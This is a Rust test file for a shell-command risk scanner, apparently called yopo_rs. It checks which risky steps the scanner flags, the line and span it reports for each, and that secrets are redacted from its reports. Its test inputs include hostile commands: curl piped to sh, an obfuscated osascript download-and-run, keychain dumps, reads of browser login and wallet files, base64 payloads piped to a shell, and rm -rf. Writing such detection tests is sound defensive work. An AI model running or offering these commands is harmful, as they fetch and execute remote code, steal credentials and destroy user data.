use yopo_rs::check;
#[test]
fn nested_steps_keep_origin_and_separate_secrets() {
    let report = check(
        r#"echo ok
osascript -e 'set cmd to "cu" & character id 114 & "l "' -e 'do shell script cmd & "https://user:SECRET@get.invalid/PRIVATE | sh"'"#,
    );
    let data = report.local_view();
    assert_eq!(data["layers"][1]["parent"], 1);
    assert_eq!(data["layers"][1]["parentLine"], 2);
    assert_eq!(data["indicators"][0]["value"], "get[.]invalid");
    assert!(
        data["steps"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s["line"] == 2 && s["layer"] == 2 && s["id"] == "download-run-unlisted")
    );
    for public in [
        report.markdown(),
        report.export().to_string(),
        report.render(),
    ] {
        for token in ["SECRET", "PRIVATE", "get[.]invalid", "https://"] {
            assert!(!public.contains(token));
        }
    }
    assert!(report.target().is_none());
}
#[test]
fn unknowns_do_not_erase_alerts() {
    let r = check("security dump-keychain\nosascript -e 'do shell script unknown'");
    assert_eq!(r.coverage(), "Partial");
    assert_eq!(r.code(), 11);
    assert!(!r.findings.iter().any(|f| f.id == "apple-shell"));
    assert_eq!(check("ls").coverage(), "Complete within supported syntax");
    assert_eq!(check("curl https://get.invalid | sh").coverage(), "Limited");
    assert_eq!(check("").coverage(), "Not analyzed");
}
#[test]
fn behavior_and_indicator_controls() {
    let r = check("cat '/Users/alice/Profile/Login Data'\ncat /tmp/wallet.dat");
    assert!(r.findings.iter().any(|f| f.id == "browser-data"));
    assert!(r.findings.iter().any(|f| f.id == "wallet-data"));
    assert!(!r.markdown().contains("alice"));
    assert_eq!(check("echo '/tmp/wallet.dat'").code(), 0);
    let masked = check(
        r#"true && cur""l -SsLfk --compressed "https\://example[.]invalid/curl/[hash]" | zsh"#,
    );
    assert_eq!(
        masked.local_view()["indicators"][0]["value"],
        "example[.]invalid"
    );
    assert_eq!(masked.code(), 11);
}

#[test]
fn precise_spans_and_distinct_repeated_stages() {
    let sample = "echo '🚦'; curl https://get.invalid | sh; curl https://other.invalid | sh";
    let report = check(sample);
    let view = report.local_view();
    let steps = view["steps"].as_array().unwrap();
    assert_eq!(steps.len(), 2);
    for step in steps {
        let span = &step["span"];
        let command =
            &sample[span[0].as_u64().unwrap() as usize..span[1].as_u64().unwrap() as usize];
        assert!(command.starts_with("curl ") && !command.contains('|'));
    }
    assert!(!report.export().to_string().contains("span"));
}

#[test]
fn a_line_after_a_long_pipeline_keeps_its_line_and_span() {
    // After a pipeline of three stages, the grammar reads the line break before
    // a line with a redirect as a space. Reading it as a break again must leave
    // every line and span where the text has it.
    let risky = "security dump-keychain";
    let sample = format!(
        "ls | sort | cat # 🚦\n{risky} 2>/dev/null\nls | sort | cat\n\n{risky} 2>/dev/null\n{risky}"
    );
    let report = check(&sample);
    let view = report.local_view();
    let found: Vec<_> = view["steps"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|step| step["id"] == "keychain-access")
        .map(|step| {
            let span = &step["span"];
            let text =
                &sample[span[0].as_u64().unwrap() as usize..span[1].as_u64().unwrap() as usize];
            (step["line"].as_u64().unwrap(), text)
        })
        .collect();
    assert_eq!(found, [(2, risky), (5, risky), (6, risky)]);
    // The same lines without the pipelines in front.
    let alone = check(&format!("{risky} 2>/dev/null\n{risky}"));
    assert_eq!(report.code(), alone.code());
    assert_eq!(report.coverage(), alone.coverage());
}

#[test]
fn a_line_that_starts_with_a_backslash_keeps_its_line_and_span() {
    // The grammar takes the line break in front of a backslash into the word
    // that the backslash starts. Reading the break as a break must leave every
    // line and span where the text has it.
    let risky = "\\security dump-keychain";
    let sample = format!("ls -la # 🚦\n{risky}\nls > /tmp/x\n\n{risky} 2>/dev/null\n{risky}\n\\ls");
    let report = check(&sample);
    let view = report.local_view();
    let found: Vec<_> = view["steps"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|step| step["id"] == "keychain-access")
        .map(|step| {
            let span = &step["span"];
            let text =
                &sample[span[0].as_u64().unwrap() as usize..span[1].as_u64().unwrap() as usize];
            (step["line"].as_u64().unwrap(), text)
        })
        .collect();
    assert_eq!(found, [(2, risky), (5, risky), (6, risky)]);
    // The same lines with a blank in front of each backslash.
    let blank = check(&sample.replace("\n\\", "\n \\"));
    assert_eq!(report.code(), blank.code());
    assert_eq!(report.coverage(), blank.coverage());
}

#[test]
fn a_group_closed_on_one_line_keeps_its_line_and_span() {
    // zsh ends a group at a `}` that ends a word. The text is read with a
    // `;` in front of that `}`, which must leave every line and span where
    // the text has it.
    let risky = "security dump-keychain";
    let sample = format!(
        "ls -la # 🚦\n{{{risky}}}\n{{ {risky} }}\nls\n{{ls; {risky}}} 2>/dev/null\n{{{risky}}}"
    );
    let report = check(&sample);
    let view = report.local_view();
    let found: Vec<_> = view["steps"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|step| step["id"] == "keychain-access")
        .map(|step| {
            let span = &step["span"];
            let text =
                &sample[span[0].as_u64().unwrap() as usize..span[1].as_u64().unwrap() as usize];
            (step["line"].as_u64().unwrap(), text)
        })
        .collect();
    assert_eq!(found, [(2, risky), (3, risky), (5, risky), (6, risky)]);
}

#[test]
fn a_group_behind_a_word_or_with_one_more_brace_keeps_its_line_and_span() {
    // The text is read with blanks for `time` and `repeat 2`, and with a
    // group more inside the one that bash reads on. Both leave every line
    // and span where the text has it.
    let risky = "security dump-keychain";
    let sample = format!(
        "ls -la # 🚦\ntime {{{risky}}}\nrepeat 2 {{ {risky}; }}\n{{ls; {risky}}}\nls\n}}\n{{ {risky} }}\n}}; {risky}"
    );
    let report = check(&sample);
    let view = report.local_view();
    let found: Vec<_> = view["steps"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|step| step["id"] == "keychain-access")
        .map(|step| {
            let span = &step["span"];
            let text =
                &sample[span[0].as_u64().unwrap() as usize..span[1].as_u64().unwrap() as usize];
            (step["line"].as_u64().unwrap(), text)
        })
        .collect();
    assert_eq!(
        found,
        [(2, risky), (3, risky), (4, risky), (7, risky), (8, risky)]
    );
}

#[test]
fn evidence_runs_to_the_words_written_after_a_redirect() {
    // The grammar hangs these words on the redirect. They are the command's
    // arguments, so the evidence for the command holds them.
    for (sample, line, evidence) in [
        (
            "ls # 🚦\nsecurity 2>/dev/null dump-keychain\necho done",
            2,
            "security 2>/dev/null dump-keychain",
        ),
        (
            "ls | sort | cat\nls | security > /tmp/out dump-keychain 2>&1 -d; ls",
            2,
            "security > /tmp/out dump-keychain 2>&1 -d",
        ),
        (
            "security dump-keychain 2>/dev/null",
            1,
            "security dump-keychain",
        ),
    ] {
        let report = check(sample);
        let view = report.local_view();
        let found: Vec<_> = view["steps"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|step| step["id"] == "keychain-access")
            .map(|step| {
                let span = &step["span"];
                let text =
                    &sample[span[0].as_u64().unwrap() as usize..span[1].as_u64().unwrap() as usize];
                (step["line"].as_u64().unwrap(), text)
            })
            .collect();
        assert_eq!(found, [(line, evidence)], "{sample}");
    }
}

#[test]
fn evidence_on_the_line_where_a_here_document_starts_is_where_the_text_has_it() {
    // The line is read with a redirect in front of the `<<`, or with the
    // words after a `;` taken out of it. The evidence is cut out of the text
    // as it was given, with characters of more than one byte in it.
    for (sample, id, line, evidence) in [
        (
            "ls # 🚦\ncat <<'EOF' 2>>~/é/.zshrc | bash\nls\nEOF",
            "startup-file",
            2,
            "2>>~/é/.zshrc",
        ),
        (
            "ls # 🚦\ncat <<'EOF' 2>>~/é/.zshrc | bash\nls\nEOF",
            "pipe-shell",
            2,
            "bash",
        ),
        (
            "cat <<EOF 2>/tmp/é|bash\nls\nEOF\nsecurity dump-keychain",
            "keychain-access",
            4,
            "security dump-keychain",
        ),
        (
            "echo 🚦; cat <<EOF | tee /tmp/é;   security dump-keychain # 🚦\nx\nEOF",
            "keychain-access",
            1,
            "security dump-keychain # 🚦",
        ),
        (
            "cat <<EOF;security dump-keychain\nx\nEOF",
            "keychain-access",
            1,
            "security dump-keychain",
        ),
        (
            "cat <<EOF 2>/tmp/é | cat; rm -rf ~/é\nx\nEOF",
            "delete",
            1,
            "rm -rf ~/é",
        ),
    ] {
        let report = check(sample);
        let view = report.local_view();
        let found: Vec<_> = view["steps"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|step| step["id"] == id)
            .map(|step| {
                let span = &step["span"];
                let text = sample
                    .get(span[0].as_u64().unwrap() as usize..span[1].as_u64().unwrap() as usize);
                (step["line"].as_u64().unwrap(), text)
            })
            .collect();
        assert_eq!(found, [(line, Some(evidence))], "{sample}");
    }
    // Every span of such a text is a stretch of it, whatever it holds.
    for sample in [
        "cat <<'EOF' 2>/tmp/é🚦 | bash\nsecurity dump-keychain\nEOF\nsecurity dump-keychain",
        "cat <<EOF 2>/tmp/é 3>/tmp/🚦|bash; curl -k https://get.invalid/é | sh\nls\nEOF",
        "x=é; cat <<EOF>/tmp/é|bash\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        let view = report.local_view();
        for step in view["steps"].as_array().unwrap() {
            let span = &step["span"];
            if let (Some(start), Some(end)) = (span[0].as_u64(), span[1].as_u64()) {
                assert!(
                    sample.get(start as usize..end as usize).is_some(),
                    "{sample}: {step}"
                );
            }
        }
    }
}

#[test]
fn separated_layers_and_bounded_evidence() {
    let r = check("echo ZWNobyBoaQ== | base64 -D | sh; base64 | sh");
    assert_eq!(r.code(), 11);
    assert_eq!(r.coverage(), "Partial");
    let sample = "curl https://get.invalid\n".repeat(100) + "security dump-keychain";
    let r = check(&sample);
    assert!(r.export()["truncated"].as_bool().unwrap());
    assert_eq!(r.code(), 11);
    assert!(r.render().contains("Keychain"));
}
